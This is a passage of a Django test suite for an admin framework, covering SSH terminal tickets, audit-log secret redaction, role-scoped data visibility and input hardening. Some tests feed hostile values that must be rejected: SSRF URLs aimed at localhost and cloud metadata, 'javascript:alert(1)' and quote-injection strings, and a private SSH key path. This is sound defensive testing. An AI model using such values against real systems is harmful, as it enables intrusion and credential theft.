            issue_terminal_ticket, verify_terminal_ticket,
        )

        cache.clear()
        user = get_user_model().objects.create_user(
            username='ops-ticket-once', password='pass12345'
        )
        server = self._create_server()
        ticket = issue_terminal_ticket(user, server, 80, 24, ttl=60)
        self.assertEqual(
            verify_terminal_ticket(ticket, consume=False)['server_id'], server.pk
        )
        self.assertEqual(
            verify_terminal_ticket(ticket, consume=False)['server_id'], server.pk
        )
        self.assertEqual(verify_terminal_ticket(ticket)['server_id'], server.pk)
        self.assertIsNone(verify_terminal_ticket(ticket))
        cache.clear()

    def test_verify_terminal_ticket_uses_atomic_consume_marker(self):
        """原子占位失败时第二次校验必须返回 None（一次性语义仍由既有测试覆盖）。"""
        from django_layuix.ops import terminal_tickets

        data = {
            'user_id': 7,
            'server_id': 9,
            'exp': time.time() + 60,
            'cols': 80,
            'rows': 24,
            'active_role_ids': [],
        }
        cache_mock = mock.Mock()
        cache_mock.get.return_value = data
        cache_mock.add.side_effect = [True, False]
        with mock.patch.object(terminal_tickets, 'cache', cache_mock):
            first = terminal_tickets.verify_terminal_ticket('atomic-ticket')
            second = terminal_tickets.verify_terminal_ticket('atomic-ticket')

        self.assertEqual(first['server_id'], 9)
        self.assertIsNone(second)
        self.assertEqual(cache_mock.add.call_count, 2)
        consumed_key = (
            terminal_tickets.TICKET_CACHE_PREFIX + 'atomic-ticket:consumed'
        )
        for call in cache_mock.add.call_args_list:
            self.assertEqual(call.args[0], consumed_key)
            self.assertEqual(call.args[1], '1')
        cache_mock.delete.assert_called_once_with(
            terminal_tickets.TICKET_CACHE_PREFIX + 'atomic-ticket'
        )

    def test_ticket_snapshots_active_role_ids(self):
        from django.core.cache import cache
        from django_layuix.ops.terminal_tickets import (
            issue_terminal_ticket, verify_terminal_ticket,
        )

        cache.clear()
        user, role = self._user_with_permissions(
            'ops-ticket-roles', 'server:terminal', 'server:terminal_shell'
        )
        user._layui_active_role_ids = [role.pk]
        ticket = issue_terminal_ticket(user, self._create_server(), 100, 30)
        data = verify_terminal_ticket(ticket, consume=False)
        self.assertEqual(data['active_role_ids'], [role.pk])
        cache.clear()

    def test_consumer_rejects_ticket_for_another_server(self):
        import asyncio
        from channels.testing import WebsocketCommunicator
        from django.core.cache import cache
        from django_layuix.ops.terminal_tickets import issue_terminal_ticket

        cache.clear()
        user = get_user_model().objects.create_user(
            username='ops-ws-other-server', password='pass12345'
        )
        ticket_server = self._create_server(name='票据服务器')
        other_server = self._create_server(name='其他服务器', host='10.99.0.2')
        ticket = issue_terminal_ticket(user, ticket_server, 80, 24, ttl=60)

        async def attempt():
            communicator = WebsocketCommunicator(
                self._consumer_application(),
                '/ws/ops/ssh/%s/?ticket=%s' % (other_server.pk, ticket),
                headers=self._consumer_headers(),
            )
            connected, _ = await communicator.connect()
            await communicator.disconnect()
            return connected

        self.assertFalse(asyncio.run(attempt()))
        cache.clear()

    def test_consumer_rejects_user_without_shell_permission(self):
        import asyncio
        from channels.testing import WebsocketCommunicator
        from django.core.cache import cache
        from django_layuix.ops.terminal_tickets import issue_terminal_ticket

        cache.clear()
        user, _role = self._user_with_permissions(
            'ops-ws-terminal-only', 'server:terminal'
        )
        server = self._create_server()
        ticket = issue_terminal_ticket(user, server, 80, 24, ttl=60)

        async def attempt():
            communicator = WebsocketCommunicator(
                self._consumer_application(),
                '/ws/ops/ssh/%s/?ticket=%s' % (server.pk, ticket),
                headers=self._consumer_headers(),
            )
            with mock.patch(
                'django_layuix.ops.consumers._get_active_user', return_value=user
            ), mock.patch(
                'django_layuix.ops.consumers._get_server', return_value=server
            ), mock.patch(
                'django_layuix.ops.consumers.has_permission', return_value=False
            ) as permission_check:
                connected, _ = await communicator.connect()
                await communicator.disconnect()
            return connected, permission_check.call_args

        connected, call = asyncio.run(attempt())
        self.assertFalse(connected)
        self.assertEqual(call.args[1], 'server:terminal_shell')
        cache.clear()

    def test_consumer_reports_invalid_resize_and_audits_redacted_input(self):
        import asyncio
        import base64
        from channels.testing import WebsocketCommunicator
        from django.core.cache import cache
        from django_layuix.ops.consumers import SshTerminalConsumer
        from django_layuix.ops.models import Server
        from django_layuix.ops.terminal_tickets import issue_terminal_ticket

        cache.clear()
        user, _role = self._user_with_permissions(
            'ops-ws-shell', 'server:terminal', 'server:terminal_shell'
        )
        server = self._create_server()
        ticket = issue_terminal_ticket(user, server, 80, 24, ttl=60)
        channel = mock.Mock()
        client = mock.Mock()

        async def idle_reader(self, _channel):
            await asyncio.Event().wait()

        async def run_case():
            communicator = WebsocketCommunicator(
                self._consumer_application(),
                '/ws/ops/ssh/%s/?ticket=%s' % (server.pk, ticket),
                headers=self._consumer_headers(),
            )
            with mock.patch(
                'django_layuix.ops.consumers._get_active_user', return_value=user
            ), mock.patch(
                'django_layuix.ops.consumers._get_server', return_value=server
            ), mock.patch(
                'django_layuix.ops.consumers.has_permission', return_value=True
            ), mock.patch.object(
                Server, 'get_ssh_client', return_value=client
            ), mock.patch.object(
                SshTerminalConsumer, '_open_shell', return_value=channel
            ), mock.patch.object(
                SshTerminalConsumer, '_read_shell', idle_reader
            ), mock.patch(
                'django_layuix.ops.models.SshOperationLog.objects.create'
            ) as audit:
                connected, _ = await communicator.connect()
                self.assertTrue(connected)
                status = await communicator.receive_json_from()
                self.assertEqual(status['status'], 'connected')
                raw_input = b'echo token=SECRET123'
                await communicator.send_json_to({
                    'type': 'input',
                    'data': base64.b64encode(raw_input).decode('ascii'),
                })
                # 非法 resize 必须返回 error，不能钳制为最小尺寸。
                await communicator.send_json_to({
                    'type': 'resize', 'cols': 0, 'rows': 24,
                })
                error = await communicator.receive_json_from()
                self.assertEqual(error, {
                    'type': 'status', 'status': 'error', 'message': 'invalid resize',
                })
                await communicator.disconnect()
            return audit

        audit = asyncio.run(run_case())
        channel.send.assert_called_once_with(b'echo token=SECRET123')
        channel.resize_pty.assert_not_called()
        self.assertTrue(audit.called)
        command = audit.call_args.kwargs['command']
        self.assertIn('<interactive shell> | input:', command)
        self.assertIn('echo token=***', command)
        self.assertNotIn('SECRET123', command)
        cache.clear()


class RbacSessionMiddlewareTests(TestCase):
    """会话表未迁移时中间件不应把普通请求变成 500。"""

    def test_unmigrated_session_table_degrades_to_anonymous(self):
        from unittest import mock

        from django.db.utils import OperationalError
        from django.http import JsonResponse
        from django.test import RequestFactory
        from django.utils.functional import SimpleLazyObject

        from django_layuix.rbac.middleware import RbacSessionMiddleware

        def broken_user():
            raise OperationalError('no such table: django_session')

        request = RequestFactory().get('/favicon.ico')
        request.user = SimpleLazyObject(broken_user)
        middleware = RbacSessionMiddleware(lambda req: JsonResponse({'ok': True}))

        response = middleware(request)

        self.assertEqual(response.status_code, 200)


class StaticAssetVersionTests(TestCase):
    """静态资源缓存参数必须与包版本一致，避免浏览器旧缓存导致全局变量缺失。"""

    def test_data_admin_script_uses_current_version(self):
        root = Path(__file__).resolve().parents[2]
        package_init = (root / 'django_layuix' / '__init__.py').read_text(encoding='utf-8')
        version = re.search(r"__version__\s*=\s*'([^']+)'", package_init).group(1)
        pages = root / 'django_layuix' / 'static' / 'layui' / 'pages'
        found = []
        for path in pages.glob('*.html'):
            source = path.read_text(encoding='utf-8')
            if 'data-admin.js' not in source:
                continue
            found.append(path.name)
            self.assertIn('data-admin.js?v=%s' % version, source, path.name)
            self.assertNotIn('data-admin.js?v=4', source, path.name)
        self.assertEqual(
            sorted(found),
            ['dept.html', 'job-level.html', 'member-level.html',
             'permission.html', 'position.html', 'region.html'],
        )


class AiCapabilitiesAndMenuRepairTests(TestCase):
    """AI 能力模板与运维菜单路径修复回归。"""

    def test_config_view_dialog_uses_cancel_button(self):
        root = Path(__file__).resolve().parents[2]
        source = (root / 'django_layuix' / 'static' / 'layui' / 'pages'
                  / 'ai-capabilities.html').read_text(encoding='utf-8')
        start = source.find('function openConfigView')
        self.assertNotEqual(start, -1)
        segment = source[start:start + 3000]
        self.assertIn("btn: [t('common.cancel')]", segment)
        self.assertNotIn("btn: [t('common.close')]", segment)

    def test_ai_form_templates_escape_literal_mustache(self):
        root = Path(__file__).resolve().parents[2]
        source = (root / 'django_layuix' / 'static' / 'layui' / 'pages'
                  / 'ai-capabilities.html').read_text(encoding='utf-8')
        # 提示词表单已移除，仅保留 Skill / MCP 两类独立表单模板。
        for tpl_id in ('skillFormTpl', 'mcpFormTpl'):
            self.assertIn('id="%s"' % tpl_id, source)
        self.assertNotIn('id="promptFormTpl"', source)
        # 字面量大括号仍需转义避免被前端模板解析。
        self.assertNotIn('placeholder="支持 {{变量名}}"', source)
        self.assertNotIn('placeholder="支持 &#123;&#123;变量名&#125;&#125;"', source)
        self.assertIn('&#123;&#125;', source)
        # 两类能力共用 resource 驱动的接口，提示词资源与渲染接口不再存在。
        self.assertNotIn('prompts: {', source)
        self.assertIn('skills: {', source)
        self.assertIn("'mcp-servers': {", source)
        self.assertIn('`/admin/api/ai/${resource}/?page=1&page_size=100`', source)
        self.assertIn('`/admin/api/ai/${resource}/save/`', source)
        self.assertIn('`/admin/api/ai/${resource}/${row.id}/delete/`', source)
        self.assertNotIn('/admin/api/ai/prompts/${row.id}/render/', source)
        self.assertNotIn('ai_prompt_render', source)
        # 三个 Tab 必须都有 lay-id，否则 element.tabChange 无法按 id 切换。
        for tab in ('config', 'skills', 'mcp-servers'):
            with self.subTest(tab=tab):
                self.assertIn('lay-id="%s"' % tab, source)
        self.assertNotIn('lay-id="prompts"', source)
        valid_tabs = re.search(r'const VALID_TABS\s*=\s*\[([^\]]+)\]', source)
        self.assertIsNotNone(valid_tabs)
        self.assertNotIn("'prompts'", valid_tabs.group(1))
        self.assertIn("element.tabChange('capTab', initialTab)", source)
        self.assertIn('VALID_TABS.includes(initialTab)', source)
        self.assertIn(".split('?')[0]", source)

    def test_ai_capability_layout_classes(self):
        """统计卡、筛选与列表/卡片结构在 Skill/MCP 两类中均存在，提示词结构已移除。"""
        root = Path(__file__).resolve().parents[2]
        source = (root / 'django_layuix' / 'static' / 'layui' / 'pages'
                  / 'ai-capabilities.html').read_text(encoding='utf-8')
        # 统计卡、筛选与列表统一收敛为 cap-* 通用类，按实际渲染标记校验两类结构。
        layouts = (
            ('skills', 'stats-skills', 'filter-skills', 'grid-skills',
             'class="cap-grid" id="grid-skills"',
             '<article class="cap-card cap-card--interactive" role="listitem"'),
            ('mcp-servers', 'stats-mcp', 'filter-mcp', 'grid-mcp-servers',
             'class="cap-grid" id="grid-mcp-servers"',
             '<article class="cap-card" role="listitem">'),
        )
        for resource, stats_id, filter_id, grid_id, list_markup, item_markup in layouts:
            with self.subTest(resource=resource):
                for element_id in (stats_id, filter_id, grid_id):
                    self.assertIn('id="%s"' % element_id, source)
                self.assertIn(list_markup, source)
                self.assertIn(item_markup, source)
        for tpl_id in ('skillFormTpl', 'mcpFormTpl'):
            self.assertIn('id="%s"' % tpl_id, source)
        for fragment in ('stats-prompts', 'filter-prompts', 'grid-prompts',
                         'class="cap-table" id="grid-prompts"',
                         '<article class="cap-row" role="row">',
                         'id="promptFormTpl"'):
            self.assertNotIn(fragment, source)

    def test_prompt_template_feature_is_removed(self):
        """提示词功能彻底移除：模型/路由/页面 Tab/VALID_TABS/迁移均不留提示词入口。"""
        root = Path(__file__).resolve().parents[2]
        package = root / 'django_layuix'
        from django_layuix.ai import models as ai_models
        from django_layuix.ai.models import SkillDefinition

        self.assertFalse(hasattr(ai_models, 'PromptTemplate'))
        urls_source = (package / 'ai' / 'urls.py').read_text(encoding='utf-8')
        self.assertNotIn('prompts/', urls_source)
        self.assertNotIn('ai_prompt_render', urls_source)
        views_source = (package / 'ai' / 'views.py').read_text(encoding='utf-8')
        self.assertNotIn('PromptTemplate', views_source)

        page = (package / 'static' / 'layui' / 'pages'
                / 'ai-capabilities.html').read_text(encoding='utf-8')
        self.assertNotIn('data-tab="prompts"', page)
        self.assertNotIn('lay-id="prompts"', page)
        self.assertNotIn('/admin/api/ai/prompts/', page)
        valid_tabs = re.search(r'const VALID_TABS\s*=\s*\[([^\]]+)\]', page)
        self.assertIsNotNone(valid_tabs)
        self.assertNotIn("'prompts'", valid_tabs.group(1))

        migration = package / 'ai' / 'migrations' / '0005_delete_prompt_template.py'
        self.assertTrue(migration.is_file())
        migration_source = migration.read_text(encoding='utf-8')
        self.assertIn('DeleteModel', migration_source)
        self.assertIn('PromptTemplate', migration_source)

        # Skill 自身的 prompt 字段属于 Skill 能力；界面文案已改为 SKILL.md 正文。
        self.assertEqual(SkillDefinition._meta.get_field('prompt').verbose_name, '技能提示词')
        self.assertIn('SKILL.md 正文', page)

    def test_init_menu_repairs_wrong_ops_menu_paths(self):
        from django.core.management import call_command

        from django_layuix.rbac.models import Menu

        call_command('init_menu', verbosity=0)
        server = Menu.objects.filter(name='服务器管理').order_by('id').first()
        ai = Menu.objects.filter(name='AI 能力').order_by('id').first()
        self.assertIsNotNone(server)
        self.assertIsNotNone(ai)

        server.path = '/static/layui/pages/monitor.html'
        server.save(update_fields=['path'])
        ai.path = '/static/layui/pages/ai-config.html'
        ai.save(update_fields=['path'])

        call_command('init_menu', verbosity=0)
        server.refresh_from_db()
        ai.refresh_from_db()
        self.assertEqual(server.path, '/static/layui/pages/server.html')
        self.assertEqual(ai.path, '/static/layui/pages/ai-capabilities.html')

    def test_ops_automation_uses_global_page_structure(self):
        root = Path(__file__).resolve().parents[2]
        pages = root / 'django_layuix' / 'static' / 'layui' / 'pages'
        source = (pages / 'ops-automation.html').read_text(encoding='utf-8')
        # 旧入口退化为兼容跳转页，按 hash 落到统一工作台对应 Tab。
        self.assertIn('/static/layui/pages/server.html#batch', source)
        self.assertIn('hashMap', source)
        for fragment in ('#batch', '#audit', '#scheduled', '#credentials'):
            self.assertIn("'%s': '%s'" % (fragment, fragment), source)

        # server.html 现在是承载原运维自动化全部功能的统一工作台。
        server = (pages / 'server.html').read_text(encoding='utf-8')
        for tab in ('servers', 'batch', 'audit', 'scheduled', 'credentials'):
            self.assertIn('data-tab="%s"' % tab, server)
        for url in ('/admin/api/ops/batch-exec/',
                    '/admin/api/ops/scheduled-commands/',
                    '/admin/api/ops/ssh-logs/',
                    '/admin/api/ops/credentials/'):
            self.assertIn(url, server)

    def test_ops_workbench_migration_and_source_contract(self):
        root = Path(__file__).resolve().parents[2]
        app = root / 'django_layuix'

        # 迁移 0021 存在且显式依赖 0020。
        migration = (app / 'rbac' / 'migrations'
                     / '0021_remove_ops_automation_menu.py')
        self.assertTrue(migration.is_file())
        source = migration.read_text(encoding='utf-8')
        self.assertIn('django_layuix_rbac', source)
        self.assertIn('0020_repair_ops_menu_paths', source)

        # init_menu 保留按 name + path 精确清理旧运维自动化菜单的逻辑。
        command = (app / 'rbac' / 'management' / 'commands'
                   / 'init_menu.py').read_text(encoding='utf-8')
        self.assertIn("OPS_AUTOMATION_MENU_NAME = '运维自动化'", command)
        self.assertIn(
            "OPS_AUTOMATION_MENU_PATH = '/static/layui/pages/ops-automation.html'",
            command,
        )
        self.assertIn('_ensure_unified_ops_workbench', command)
        self.assertIn('menu.delete()', command)

        # 旧跳转页不再承载 batch-exec 业务接口，接口已全部迁入统一工作台。
        pages = app / 'static' / 'layui' / 'pages'
        automation = (pages / 'ops-automation.html').read_text(encoding='utf-8')
        self.assertNotIn('batch-exec', automation)
        server = (pages / 'server.html').read_text(encoding='utf-8')
        for url in ('/admin/api/ops/batch-exec/',
                    '/admin/api/ops/scheduled-commands/',
                    '/admin/api/ops/ssh-logs/',
                    '/admin/api/ops/credentials/'):
            self.assertIn(url, server)


class PermissionPathRepairTests(TestCase):
    """权限路径规范化不得把合法的多映射页面改回首个路径。"""

    def test_repair_permission_paths_preserves_valid_server_page(self):
        from django_layuix.rbac.models import Menu
        from django_layuix.rbac.permission_registry import (
            page_paths_for_permission, repair_permission_paths,
        )

        paths = page_paths_for_permission('server:view')
        self.assertIn('/static/layui/pages/server.html', paths)
        self.assertIn('/static/layui/pages/monitor.html', paths)
        self.assertIn('/static/layui/pages/ops-automation.html', paths)

        menu = Menu.objects.create(
            name='服务器管理路径回归', permission='server:view',
            path='/static/layui/pages/server.html', menu_type=2,
        )
        repair_permission_paths()
        menu.refresh_from_db()
        self.assertEqual(menu.path, '/static/layui/pages/server.html')

    def test_example_serve_static_setting_reads_environment(self):
        root = Path(__file__).resolve().parents[2]
        source = (root / 'example' / 'myproject' / 'settings.py').read_text(encoding='utf-8')
        self.assertIn("os.environ.get('LAYUIX_SERVE_STATIC', '1')", source)


class FinalHardeningRegressionTests(TestCase):
    """最终加固回归：数据范围、输入校验、脱敏与前端静态源码。"""

    def _create_admin(self, username):
        return get_user_model().objects.create_superuser(
            username=username, email='%s@example.com' % username,
            password='pass12345',
        )

    def _create_scoped_user(self, username, scope_node, *permissions):
        user = get_user_model().objects.create_user(
            username=username, password='pass12345'
        )
        role = Role.objects.create(
            name='%s 数据范围角色' % username,
            code='%s-scope-role' % username,
            scope_node=scope_node,
        )
        role.menus.add(*[
            Menu.objects.create(
                name='%s-%s' % (username, permission),
                menu_type=3, permission=permission,
            )
            for permission in permissions
        ])
        user.roles.add(role)
        return user

    def test_server_admin_form_and_fieldsets_exclude_sensitive_fields(self):
        from django.contrib import admin as django_admin

        from django_layuix.ops.admin import ServerAdmin
        from django_layuix.ops.models import Server

        model_admin = ServerAdmin(Server, django_admin.site)
        form_fields = set(model_admin.get_form(None).base_fields)
        self.assertNotIn('password', form_fields)
        self.assertNotIn('private_key', form_fields)
        configured = [
            name for _title, options in model_admin.fieldsets
            for name in options['fields']
        ]
        self.assertNotIn('password', configured)
        self.assertNotIn('private_key', configured)

    def test_get_request_body_rejects_json_arrays_and_scalars(self):
        from django_layuix.ops.views import get_request_body

        for payload in ('[1, 2]', '123', '"plain"', 'true', 'null'):
            with self.subTest(payload=payload):
                request = RequestFactory().post(
                    '/', data=payload, content_type='application/json'
                )
                self.assertEqual(get_request_body(request), {})

    def test_log_path_whitelist_denies_home_unless_configured(self):
        from django_layuix.ops.server_views import (
            DEFAULT_LOG_ALLOWED_DIRS, _validate_log_path,
        )

        self.assertNotIn('/home', DEFAULT_LOG_ALLOWED_DIRS.split(','))
        error, path = _validate_log_path('/home/x/.ssh/id_rsa')
        self.assertTrue(error)
        self.assertIsNone(path)
        with override_settings(LAYUIX_OPS_LOG_ALLOWED_DIRS='/home'):
            error, path = _validate_log_path('/home/x/.ssh/id_rsa')
            self.assertIsNone(error)
            self.assertEqual(path, '/home/x/.ssh/id_rsa')

    def test_ssh_operation_logs_are_hidden_outside_user_scope(self):
        from django_layuix.ops.models import Server, SshOperationLog

        user = self._create_scoped_user(
            'log-scope-user', 'east-region', 'server:view_log'
        )
        own_server = Server.objects.create(
            name='东区日志服务器', host='10.10.0.1', username='root',
            scope_node='east-region',
        )
        other_server = Server.objects.create(
            name='西区日志服务器', host='10.10.1.1', username='root',
            scope_node='west-region',
        )
        own_log = SshOperationLog.objects.create(
            user=user, server=own_server, command='echo own',
        )
        foreign_log = SshOperationLog.objects.create(
            user=user, server=other_server, command='echo foreign',
        )
        force_login_with_token(self.client, user)

        response = self.client.get('/admin/api/ops/ssh-logs/')
        self.assertEqual(response.status_code, 200)
        ids = {row['id'] for row in response.json()['data']['list']}
        self.assertIn(own_log.pk, ids)
        self.assertNotIn(foreign_log.pk, ids)

        response = self.client.get('/admin/api/ops/ssh-logs/%s/' % foreign_log.pk)
        self.assertEqual(response.status_code, 404)
        response = self.client.get('/admin/api/ops/ssh-logs/%s/' % own_log.pk)
        self.assertEqual(response.status_code, 200)

    def test_scheduled_commands_are_hidden_outside_user_scope(self):
        from django_layuix.ops.models import ScheduledCommand, Server

        user = self._create_scoped_user(
            'sched-scope-user', 'east-region', 'server:view', 'server:delete'
        )
        own_server = Server.objects.create(
            name='东区任务服务器', host='10.20.0.1', username='root',
            scope_node='east-region',
        )
        other_server = Server.objects.create(
            name='西区任务服务器', host='10.20.1.1', username='root',
            scope_node='west-region',
        )
        own_task = ScheduledCommand.objects.create(
            name='东区任务', code='scope-own-task',
            cron_expression='*/5 * * * *', command='echo own',
        )
        own_task.servers.add(own_server)
        foreign_task = ScheduledCommand.objects.create(
            name='西区任务', code='scope-foreign-task',
            cron_expression='*/5 * * * *', command='echo foreign',
        )
        foreign_task.servers.add(other_server)
        force_login_with_token(self.client, user)

        from django_layuix.ops.common_views import _visible_scheduled_commands

        visible = _visible_scheduled_commands(ScheduledCommand.objects.all(), user)
        self.assertIn(own_task, visible)
        self.assertNotIn(foreign_task, visible)

        response = self.client.get('/admin/api/ops/scheduled-commands/')
        self.assertEqual(response.status_code, 200)
        ids = {row['id'] for row in response.json()['data']['list']}
        self.assertIn(own_task.pk, ids)
        self.assertNotIn(foreign_task.pk, ids)

        # 范围外任务不能通过 delete 接口触达，未命中必须返回 404 而非 500，
        # 数据库行也必须原样保留。
        tolerant_client = Client(raise_request_exception=False)
        force_login_with_token(tolerant_client, user)
        response = tolerant_client.delete(
            '/admin/api/ops/scheduled-commands/%s/delete/' % foreign_task.pk
        )
        self.assertEqual(response.status_code, 404)
        self.assertTrue(ScheduledCommand.objects.filter(pk=foreign_task.pk).exists())

    @skipUnless(HAS_CHANNELS, '终端 Consumer 测试需要 channels（ops extra）')
    def test_terminal_transcript_masks_password_after_prompt(self):
        import asyncio
        import base64
        import json as json_module

        from django_layuix.ops.consumers import SshTerminalConsumer
        from django_layuix.ops.security import (
            ends_with_secret_prompt, redact_terminal_transcript,
        )

        # mysql -uroot -p 触发远端 "Enter password:" 提示后，下一段输入整段脱敏。
        self.assertTrue(ends_with_secret_prompt('Enter password:'))
        masked = redact_terminal_transcript('Enter password: \nSecretPass123')
        self.assertNotIn('SecretPass123', masked)
        # 内联 -p 密码同样被现有规则覆盖。
        self.assertNotIn(
            'SecretPass123',
            redact_terminal_transcript('mysql -uroot -pSecretPass123'),
        )

        consumer = SshTerminalConsumer()
        consumer._ensure_state()
        consumer._awaiting_secret = True
        payload = base64.b64encode(b'SecretPass123').decode('ascii')
        asyncio.run(consumer.receive(text_data=json_module.dumps({
            'type': 'input', 'data': payload,
        })))
        self.assertNotIn('SecretPass123', consumer._audit_input)
        self.assertIn('***', consumer._audit_input)

    def test_x_forwarded_for_is_used_only_for_trusted_proxy(self):
        from django.http import HttpResponse

        from django_layuix.rbac.middleware import OperationLogMiddleware

        from .models import OperationLog

        middleware = OperationLogMiddleware(lambda request: None)
        request = RequestFactory().post('/admin/api/rbac/ip-demo/')
        request.META.update({
            'REMOTE_ADDR': '10.0.0.1',
            'HTTP_X_FORWARDED_FOR': '203.0.113.9, 10.0.0.1',
        })
        trusted = dict(
            LAYUIX_TRUST_X_FORWARDED_FOR=True,
            LAYUIX_TRUSTED_PROXY_IPS=['10.0.0.1'],
        )
        with override_settings(**trusted):
            self.assertEqual(middleware._get_client_ip(request), '203.0.113.9')

        request.META['REMOTE_ADDR'] = '192.0.2.10'
        with override_settings(**trusted):
            self.assertEqual(middleware._get_client_ip(request), '192.0.2.10')

        request.META['REMOTE_ADDR'] = '10.0.0.1'
        request.META['HTTP_X_FORWARDED_FOR'] = 'not-an-ip'
        with override_settings(**trusted):
            self.assertEqual(middleware._get_client_ip(request), '10.0.0.1')

        request.META['HTTP_X_FORWARDED_FOR'] = '203.0.113.9'
        request.user = self._create_admin('xff-log-admin')
        with override_settings(**trusted):
            middleware._record_log(request, HttpResponse(status=200))
        self.assertEqual(OperationLog.objects.latest('pk').ip, '203.0.113.9')

    def test_operation_log_module_uses_friendly_names(self):
        from django_layuix.rbac.middleware import OperationLogMiddleware

        from .models import OperationLog

        middleware = OperationLogMiddleware(lambda request: None)
        self.assertEqual(middleware._get_module('/admin/api/ops/theme/list/'), '主题编辑器')
        self.assertEqual(middleware._get_module('/admin/api/ops/monitor/'), '监控平台')

        admin = self._create_admin('module-label-admin')
        force_login_with_token(self.client, admin)
        OperationLog.objects.create(
            user=admin, module='theme', action='新增theme',
            ip='127.0.0.1', method='POST', url='/admin/api/ops/theme/save/',
        )
        response = self.client.get('/admin/api/rbac/logs/', {'page': 1, 'page_size': 10})
        self.assertEqual(response.status_code, 200, response.content)
        rows = response.json()['data']['list']
        theme_row = next((row for row in rows if row['module'] == 'theme'), None)
        self.assertIsNotNone(theme_row)
        self.assertEqual(theme_row['module_display'], '主题编辑器')

    def test_ai_base_url_save_rejects_private_and_injected_values(self):
        admin = self._create_admin('ai-ssrf-admin')
        force_login_with_token(self.client, admin)
        unsafe_urls = (
            'http://127.0.0.1',
            'http://169.254.169.254/latest/meta-data',
            'http://169.264.169.254',
            'javascript:alert(1)',
            'https://api.example.com/v1"',
            "https://api.example.com/v1'",
        )
        for index, base_url in enumerate(unsafe_urls):
            with self.subTest(base_url=base_url):
                response = self.client.post('/admin/api/ai/config/save/', {
                    'name': 'unsafe-%s' % index, 'provider': 'custom',
                    'api_key': 'sk-test', 'model': 'test-model',
                    'base_url': base_url,
                }, content_type='application/json')
                self.assertEqual(response.status_code, 400)

    def test_ai_base_url_public_https_and_private_override(self):
        admin = self._create_admin('ai-public-admin')
        force_login_with_token(self.client, admin)
        payload = {
            'name': 'public-config', 'provider': 'custom',
            'api_key': 'sk-test', 'model': 'test-model',
            'base_url': 'https://api.example.com/v1',
        }
        public_info = (None, None, None, '', ('93.184.216.34', 443))
        with mock.patch(
            'django_layuix.ai.views.socket.getaddrinfo',
            return_value=[public_info],
        ):
            response = self.client.post(
                '/admin/api/ai/config/save/', payload,
                content_type='application/json',
            )
        self.assertEqual(response.status_code, 200)

        with override_settings(LAYUIX_AI_ALLOW_PRIVATE_BASE_URL=True):
            response = self.client.post('/admin/api/ai/config/save/', dict(
                payload, name='private-allowed', base_url='http://127.0.0.1/v1',
            ), content_type='application/json')
        self.assertEqual(response.status_code, 200)

    def test_ai_config_test_rejects_stored_private_base_url(self):
        from django_layuix.ai.models import AIModelConfig

        row = AIModelConfig.objects.create(
            name='private-base', provider='custom', api_key='sk-test',
            model='test-model', base_url='http://127.0.0.1',
        )
        admin = self._create_admin('ai-test-admin')
        force_login_with_token(self.client, admin)
        response = self.client.post(
            '/admin/api/ai/config/test/', {'id': row.pk},
            content_type='application/json',
        )
        self.assertEqual(response.status_code, 400)

    def test_system_config_image_urls_reject_javascript_and_quotes(self):
        from .models import SystemConfig

        admin = self._create_admin('config-url-admin')
        force_login_with_token(self.client, admin)
        for key in ('logo_url', 'favicon_url'):
            row, _created = SystemConfig.objects.update_or_create(
                key=key, defaults={'config_type': 'image', 'value': ''},
            )
            for bad_value in (
                'javascript:alert(1)',
                'https://example.com/logo.png"',
                "https://example.com/logo.png'",
            ):
                with self.subTest(key=key, value=bad_value):
                    response = self.client.put(
                        '/admin/api/rbac/configs/%s/update/' % row.pk,
                        {'value': bad_value}, content_type='application/json',
                    )
                    self.assertEqual(response.status_code, 400)
            response = self.client.put(
                '/admin/api/rbac/configs/%s/update/' % row.pk,
                {'value': 'https://example.com/logo.png'},
                content_type='application/json',
            )
            self.assertEqual(response.status_code, 200)

    def test_ai_set_default_rejects_inactive_config(self):
        from django_layuix.ai.models import AIModelConfig

        inactive = AIModelConfig.objects.create(
            name='inactive-config', provider='custom', model='model-a',
            api_key='sk-a', is_active=False,
        )
        active = AIModelConfig.objects.create(
            name='active-config', provider='custom', model='model-b',
            api_key='sk-b', is_active=True,
        )
        admin = self._create_admin('ai-default-admin')
        force_login_with_token(self.client, admin)

        response = self.client.post(
            '/admin/api/ai/config/%s/set-default/' % inactive.pk,
            {}, content_type='application/json',
        )
        self.assertEqual(response.status_code, 400)
        inactive.refresh_from_db()
        self.assertFalse(inactive.is_default)

        response = self.client.post(
            '/admin/api/ai/config/%s/set-default/' % active.pk,
            {}, content_type='application/json',
        )
        self.assertEqual(response.status_code, 200)
        active.refresh_from_db()
        self.assertTrue(active.is_default)

    def test_ai_config_save_updates_only_target_row(self):
        from django_layuix.ai.models import AIModelConfig

        target = AIModelConfig.objects.create(
            name='target-config', provider='custom', model='old-model',
            api_key='sk-target-original', base_url='https://old.example.com/v1',
        )
        other = AIModelConfig.objects.create(
            name='other-config', provider='custom', model='other-model',
            api_key='sk-other-original', base_url='https://other.example.com/v1',
        )
        admin = self._create_admin('ai-save-admin')
        force_login_with_token(self.client, admin)

        public_info = (None, None, None, '', ('93.184.216.34', 443))
        with mock.patch(
            'django_layuix.ai.views.socket.getaddrinfo',
            return_value=[public_info],
        ):
            response = self.client.post('/admin/api/ai/config/save/', {
                'id': target.pk, 'name': 'target-updated', 'provider': 'custom',
                'model': 'new-model', 'api_key': 'sk-target-new',
                'base_url': 'https://new.example.com/v1', 'max_tokens': 4096,
            }, content_type='application/json')
        self.assertEqual(response.status_code, 200)

        target.refresh_from_db()
        other.refresh_from_db()
        self.assertEqual(target.api_key, 'sk-target-new')
        self.assertEqual(target.model, 'new-model')
        self.assertEqual(target.max_tokens, 4096)
        self.assertEqual(other.api_key, 'sk-other-original')
        self.assertEqual(other.model, 'other-model')
        self.assertEqual(other.base_url, 'https://other.example.com/v1')

    def test_ai_config_update_preserves_max_tokens_when_omitted(self):
        from django_layuix.ai.models import AIModelConfig

        target = AIModelConfig.objects.create(
            name='target-config', provider='custom', model='old-model',
            api_key='sk-target-original', base_url='https://old.example.com/v1',
            max_tokens=4096,
        )
        admin = self._create_admin('ai-keep-tokens-admin')
        force_login_with_token(self.client, admin)
        public_info = (None, None, None, '', ('93.184.216.34', 443))
        with mock.patch(
            'django_layuix.ai.views.socket.getaddrinfo',
            return_value=[public_info],
        ):
            response = self.client.post('/admin/api/ai/config/save/', {
                'id': target.pk, 'name': 'target-updated', 'provider': 'custom',
                'model': 'new-model', 'api_key': 'sk-target-new',
                'base_url': 'https://new.example.com/v1',
            }, content_type='application/json')
        self.assertEqual(response.status_code, 200)
        target.refresh_from_db()
